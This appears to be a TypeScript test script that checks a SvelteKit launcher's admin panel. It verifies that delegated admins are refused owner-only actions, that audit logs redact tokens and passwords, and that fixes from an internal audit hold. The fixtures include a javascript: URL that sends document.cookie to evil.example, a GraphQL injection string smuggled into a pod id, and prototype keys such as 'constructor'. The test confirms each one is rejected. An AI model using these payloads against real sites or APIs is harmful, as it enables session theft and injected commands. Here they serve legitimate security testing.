/**
 * Contract check for the `/admin` owner-only actions and the admin audit log:
 *   pnpm --filter launcher-api check:admin-guards
 *
 * Posts forms to the REAL `/admin` actions table (`routes/(app)/admin/+page.server.ts`, wrapped by
 * `withAdminGuards`). Two boundaries are replaced: the database, by a stand-in that records every
 * query (`lib/recordingDb.ts`), and the role-override store, so a `developer` holds the delegable
 * `adminPanel` capability — a delegated admin.
 *
 * Why: `adminPanel` can be granted to any role, and the panel used to let such a delegate reveal or
 * rotate the deploy token (owner-only at `PUT /api/launcher/deploy-token`), reset any non-admin's
 * password, grant its own role every capability, and purge projects. Pinned here:
 *  - a delegate is refused each owner-only action with a 403, BEFORE the action touches anything;
 *  - a delegate keeps what stays delegable (its own password, a user's tools), and the owner keeps
 *    everything — the controls that show the refusals are the guard's, not a harness that refuses all;
 *  - every mutating action, refused or not, writes one `admin_audit` row naming the actor, action
 *    and target, and no row carries a password or a deploy token;
 *  - reads leave no row, a thrown refusal is logged and still thrown, and a table that lacks an
 *    owner-only action fails at load instead of leaving it delegable.
 *
 * And what the 2026-12-21 read of every action found (`docs/reports/2026-12-21-admin-actions.md`):
 * a game card's URL is https or refused, a client that still has projects is not deleted, the
 * last admin without an expiry date keeps none, a pod id is a pod id, and a tool key is a tool.
 */
import { mock } from 'node:test';
import { isActionFailure, isHttpError } from '@sveltejs/kit';
import { argsOf, recordingDb, type Answer } from './lib/recordingDb.ts';

const DOC_SECRET = 'env-bootstrap-deploy-token-0123456789abcdef';
process.env.EDITOR_DOC_SECRET = DOC_SECRET;

/** What the stand-in database answers; nothing unless a block below sets it. */
let answer: Answer = () => [];
const { db, log } = recordingDb((call) => answer(call));
const roleWrites: string[] = [];

const server = (path: string): string => new URL(`../src/lib/server/${path}`, import.meta.url).href;
mock.module(server('db/index.ts'), { namedExports: { getDb: () => db } });
mock.module(server('roleToolAccess.ts'), {
	namedExports: {
		getRoleOverrides: async (role: string) => (role === 'developer' ? { adminPanel: true } : {}),
		getAllRoleOverrides: async () => ({}),
		setRoleOverride: async (role: string, key: string, granted: boolean) => {
			roleWrites.push(`${role}:${key}=${granted}`);
		},
		clearRoleOverride: async (role: string, key: string) => {
			roleWrites.push(`${role}:${key}=default`);
		},
	},
});

const { actions } = await import('../src/routes/(app)/admin/+page.server.ts');
const { withAdminGuards } = await import('../src/lib/server/adminActions.ts');
const { OWNER_ONLY_ADMIN_ACTIONS } = await import('../src/lib/accessRules.ts');

let checks = 0;
let failures = 0;

function check(label: string, actual: unknown, expected: unknown): void {
	checks++;
	const a = JSON.stringify(actual);
	const e = JSON.stringify(expected);
	if (a === e) return;
	failures++;
	console.error(`FAIL  ${label}\n        expected ${e}\n        got      ${a}`);
}

const OWNER = { id: 'u-owner', email: 'owner@invisiblewall.org', name: 'Owner', role: 'admin' };
const DELEGATE = { id: 'u-dele', email: 'dele@invisiblewall.org', name: 'Dele', role: 'developer' };
const ARTIST = { id: 'u-art', email: 'art@invisiblewall.org', name: 'Art', role: 'artist' };
type Caller = typeof OWNER;

type Outcome =
	| { kind: 'ok'; data: Record<string, unknown> }
	| { kind: 'fail'; status: number; error: unknown }
	| { kind: 'threw'; status: number | null };

type Event = Parameters<(typeof actions)[string]>[0];

/** Post `fields` to `?/<action>` as `caller`; the log then holds only what this request did. */
async function post(
	action: string,
	caller: Caller,
	fields: Record<string, string> = {},
): Promise<Outcome> {
	const body = new FormData();
	for (const [k, v] of Object.entries(fields)) body.set(k, v);
	return postForm(action, caller, body);
}

/** As {@link post}, for a form that repeats a field. */
async function postForm(action: string, caller: Caller, body: FormData): Promise<Outcome> {
	log.length = 0;
	roleWrites.length = 0;
	const event = {
		request: new Request(`http://launcher.test/admin?/${action}`, { method: 'POST', body }),
		locals: { user: caller },
		cookies: { get: () => 'raw-session-token', set: () => {} },
		url: new URL(`http://launcher.test/admin?/${action}`),
		getClientAddress: () => '203.0.113.5',
	} as unknown as Event;
	try {
		const result = await actions[action](event);
		if (isActionFailure(result)) {
			return {
				kind: 'fail',
				status: result.status,
				error: (result.data as { error?: unknown }).error,
			};
		}
		return { kind: 'ok', data: (result ?? {}) as Record<string, unknown> };
	} catch (e) {
		return { kind: 'threw', status: isHttpError(e) ? e.status : null };
	}
}

interface AuditRow {
	actorId: string;
	action: string;
	target: string | null;
	details: { fields: Record<string, unknown>; outcome: string; status?: number };
}
const auditRows = (): AuditRow[] =>
	log
		.filter((c) => c.op === 'insert' && c.table === 'admin_audit')
		.map((c) => argsOf(c, 'values')?.[0] as AuditRow);
const otherQueries = (): string[] =>
	log.filter((c) => c.table !== 'admin_audit').map((c) => `${c.op} ${c.table}`);

const TOKEN = 'typed-deploy-token-ABCDEFGHIJKLMNOPQRSTUVWXYZ';
const PASSWORD = 'a brand new passphrase';

// ── A delegated admin is refused every owner-only action, before it runs ──────
const REFUSED: [action: string, fields: Record<string, string>][] = [
	['revealDeployToken', {}],
	['setDeployToken', { token: TOKEN }],
	['rotateDeployToken', {}],
	['resetPassword', { userId: 'u-other', password: PASSWORD }],
	['setRoleToolAccess', { role: 'developer', toolKey: 'gamePublish', mode: 'grant' }],
	['setToolAccess', { userId: DELEGATE.id, toolKey: 'pipelineBugFix', mode: 'grant' }],
	['purgeProject', { key: 'acme', confirmKey: 'acme' }],
];
check(
	'every owner-only action is exercised here',
	[...new Set(REFUSED.map(([a]) => a))].sort(),
	[...OWNER_ONLY_ADMIN_ACTIONS].sort(),
);
for (const [action, fields] of REFUSED) {
	const outcome = await post(action, DELEGATE, fields);
	check(`delegate ?/${action} is a 403`, outcome.kind === 'fail' && outcome.status, 403);
	check(`delegate ?/${action} touches nothing`, [otherQueries(), roleWrites], [[], []]);
	const rows = auditRows();
	check(
		`delegate ?/${action} is logged as refused`,
		rows.map((r) => [r.actorId, r.action, r.details.outcome, r.details.status]),
		[[DELEGATE.id, action, 'refused', 403]],
	);
	check(
		`…and the log keeps no secret`,
		JSON.stringify(rows).includes(TOKEN) || JSON.stringify(rows).includes(PASSWORD),
		false,
	);
}

// ── What stays delegable still works for the delegate ─────────────────────────
{
	const own = await post('resetPassword', DELEGATE, { userId: DELEGATE.id, password: PASSWORD });
	check('delegate may still reset their OWN password', own.kind, 'ok');
	check('…which writes it', otherQueries().includes('update users'), true);

	const tool = await post('setToolAccess', DELEGATE, {
		userId: ARTIST.id,
		toolKey: 'storybook',
		mode: 'grant',
	});
	check("delegate may still set a user's tools", tool.kind, 'ok');
	check(
		'…and that write is logged with its target',
		auditRows().map((r) => [r.action, r.target, r.details.outcome]),
		[['setToolAccess', `userId=${ARTIST.id}`, 'ok']],
	);
}

// ── The owner keeps every owner-only action ───────────────────────────────────
{
	const reveal = await post('revealDeployToken', OWNER);
	check(
		'owner may reveal the deploy token',
		reveal.kind === 'ok' && reveal.data.deployToken,
		DOC_SECRET,
	);
	check(
		'the reveal is logged without the token',
		[auditRows().length, JSON.stringify(auditRows()).includes(DOC_SECRET)],
		[1, false],
	);

	const set = await post('setDeployToken', OWNER, { token: TOKEN });
	check('owner may set the deploy token', set.kind, 'ok');
	check(
		'the typed token is redacted in the log',
		auditRows().map((r) => r.details.fields.token),
		['[redacted]'],
	);
	check('and appears nowhere in it', JSON.stringify(auditRows()).includes(TOKEN), false);

	const reset = await post('resetPassword', OWNER, { userId: 'u-other', password: PASSWORD });
	check("owner may reset another user's password", reset.kind, 'ok');
	check(
		'the password is redacted in the log',
		auditRows().map((r) => [r.target, r.details.fields.password]),
		[['userId=u-other', '[redacted]']],
	);

	const grant = await post('setRoleToolAccess', OWNER, {
		role: 'developer',
		toolKey: 'gamePublish',
		mode: 'grant',
	});
	check(
		"owner may change a role's grants",
		[grant.kind, roleWrites],
		['ok', ['developer:gamePublish=true']],
	);

	// No such deleted project in the empty store: refused by the action itself, not the guard.
	const purge = await post('purgeProject', OWNER, { key: 'acme', confirmKey: 'acme' });
	check('owner reaches the purge action', purge.kind === 'fail' && purge.status, 400);
	check(
		'…and a refusal from the action is logged with its status',
		auditRows().map((r) => [r.action, r.target, r.details.outcome, r.details.status]),
		[['purgeProject', 'key=acme', 'refused', 400]],
	);
}

// ── The rest of the log's rules ───────────────────────────────────────────────
{
	await post('loadSessions', OWNER, { userId: ARTIST.id });
	check('a read leaves no audit row', auditRows().length, 0);

	const threw = await post('setActive', ARTIST, { userId: DELEGATE.id, active: 'false' });
	check('a caller without adminPanel is still refused by the action', threw, {
		kind: 'threw',
		status: 403,
	});
	check(
		'…and the attempt is logged',
		auditRows().map((r) => [r.actorId, r.action, r.details.outcome, r.details.status]),
		[[ARTIST.id, 'setActive', 'error', 403]],
	);
}
{
	let thrown = '';
	try {
		withAdminGuards({ revealDeployToken: async () => ({}) });
	} catch (e) {
		thrown = e instanceof Error ? e.message : String(e);
	}
	check(
		'a table missing an owner-only action fails at load, naming it',
		thrown.includes('"setDeployToken"'),
		true,
	);
}

// ── The admin actions audit (2026-12-21): what each action now refuses ───────
{
	const selects = (rows: Record<string, unknown[]>): Answer => {
		return (call) => (call.op === 'select' ? (rows[call.table] ?? []) : []);
	};

	// D1: a game card's URL is a link every user of the project can click.
	const script = 'javascript:fetch(`//evil.example/?${document.cookie}`)';
	const created = await post('createGame', OWNER, { key: 'g1', name: 'G1', url: script });
	check(
		'createGame refuses a URL that is not https',
		created.kind === 'fail' && created.status,
		400,
	);
	check('…and creates no card', otherQueries().includes('insert games'), false);
	const plain = await post('createGame', OWNER, { key: 'g1', name: 'G1', url: '' });
	check('createGame with no URL still fills the default one', plain.kind, 'ok');

	answer = selects({ games: [{ key: 'g1' }] });
	const set = await post('setGameUrl', OWNER, { key: 'g1', url: script });
	check('setGameUrl refuses a URL that is not https', set.kind === 'fail' && set.status, 400);
	check('…and writes nothing', otherQueries().includes('update games'), false);
	const http = await post('setGameUrl', OWNER, { key: 'g1', url: 'http://games.test/g1/' });
	check('setGameUrl refuses plain http', http.kind === 'fail' && http.status, 400);
	const https = await post('setGameUrl', OWNER, { key: 'g1', url: 'https://games.test/g1/' });
	check('setGameUrl takes an https URL', [https.kind, otherQueries().includes('update games')], ['ok', true]); // prettier-ignore
	const cleared = await post('setGameUrl', OWNER, { key: 'g1', url: '' });
	check('setGameUrl still clears the URL', cleared.kind, 'ok');

	// D2: deleting a client must not unassign its projects from under their files.
	answer = selects({
		clients: [{ key: 'acme' }],
		projects: [
			{ key: 'p1', deletedAt: null },
			{ key: 'p2', deletedAt: new Date(0) },
		],
	});
	const kept = await post('deleteClient', OWNER, { key: 'acme' });
	check('deleteClient refuses a client that still has projects', kept.kind === 'fail' && kept.status, 400); // prettier-ignore
	check(
		'…naming them, the deleted ones too',
		kept.kind === 'fail' && String(kept.error).includes('p1, p2 (deleted)'),
		true,
	);
	check('…and deletes nothing', otherQueries().includes('delete clients'), false);
	answer = selects({ clients: [{ key: 'acme' }] });
	const gone = await post('deleteClient', OWNER, { key: 'acme' });
	check('deleteClient deletes a client with no project', [gone.kind, otherQueries().includes('delete clients')], ['ok', true]); // prettier-ignore

	// D3: the only admin without an expiry date cannot be given one.
	const nextYear = new Date(Date.now() + 365 * 86_400_000).toISOString();
	answer = selects({ users: [{ id: OWNER.id, role: 'admin', active: true, expiresAt: null }] });
	const lockout = await post('setExpiry', OWNER, { userId: OWNER.id, expiresAt: nextYear });
	check('setExpiry refuses a future date on the only permanent admin', lockout.kind === 'fail' && lockout.status, 400); // prettier-ignore
	check('…and writes nothing', otherQueries().includes('update users'), false);
	const other = await post('setExpiry', OWNER, { userId: ARTIST.id, expiresAt: nextYear });
	check('setExpiry still dates an account that is not an admin', [other.kind, otherQueries().includes('update users')], ['ok', true]); // prettier-ignore
	answer = selects({
		users: [
			{ id: OWNER.id, role: 'admin', active: true, expiresAt: null },
			{ id: 'u-admin2', role: 'admin', active: true, expiresAt: null },
		],
	});
	const spare = await post('setExpiry', OWNER, { userId: 'u-admin2', expiresAt: nextYear });
	check('setExpiry dates an admin while another has no date', spare.kind, 'ok');
	const clear = await post('setExpiry', OWNER, { userId: OWNER.id, expiresAt: '' });
	check('setExpiry always clears a date', clear.kind, 'ok');
	answer = () => [];

	// D4: a pod id goes into the RunPod API call and the pod's host name.
	const { isValidRunpodPodId } = await import('../src/lib/server/appSettings.ts');
	const injected = 'a"}) { id } podTerminate(input:{podId:"b';
	check(
		'a pod id is letters, digits, - and _',
		['abc123def456xy', injected, 'evil.example/x?', 'a\nb', ''].map(isValidRunpodPodId),
		[true, false, false, false, false],
	);
	const badPod = new FormData();
	badPod.append('podId', 'abc123def456xy');
	badPod.append('podId', injected);
	const pods = await postForm('setRunpodPods', OWNER, badPod);
	check('setRunpodPods refuses a list holding anything else', pods.kind === 'fail' && pods.status, 400); // prettier-ignore
	check('…and saves nothing', otherQueries().includes('insert app_settings'), false);
	const goodPod = new FormData();
	goodPod.append('podId', 'abc123def456xy');
	const saved = await postForm('setRunpodPods', OWNER, goodPod);
	check('setRunpodPods saves a real id', [saved.kind, otherQueries().includes('insert app_settings')], ['ok', true]); // prettier-ignore

	// D5: `TOOLS` is a plain object, so `TOOLS['constructor']` is truthy.
	const proto = await post('setToolAccess', OWNER, { userId: ARTIST.id, toolKey: 'constructor', mode: 'grant' }); // prettier-ignore
	check('setToolAccess refuses a key that is no tool', proto.kind === 'fail' && proto.status, 400);
	check('…and writes no grant', otherQueries().includes('insert user_tool_access'), false);
	const roleProto = await post('setRoleToolAccess', OWNER, { role: 'developer', toolKey: 'toString', mode: 'grant' }); // prettier-ignore
	check('setRoleToolAccess refuses one too', [roleProto.kind === 'fail' && roleProto.status, roleWrites], [400, []]); // prettier-ignore
}

console.log();
if (failures) {
	console.error(`${failures} of ${checks} admin-guard checks FAILED`);
	process.exit(1);
}
console.log(`all ${checks} admin-guard checks pass`);
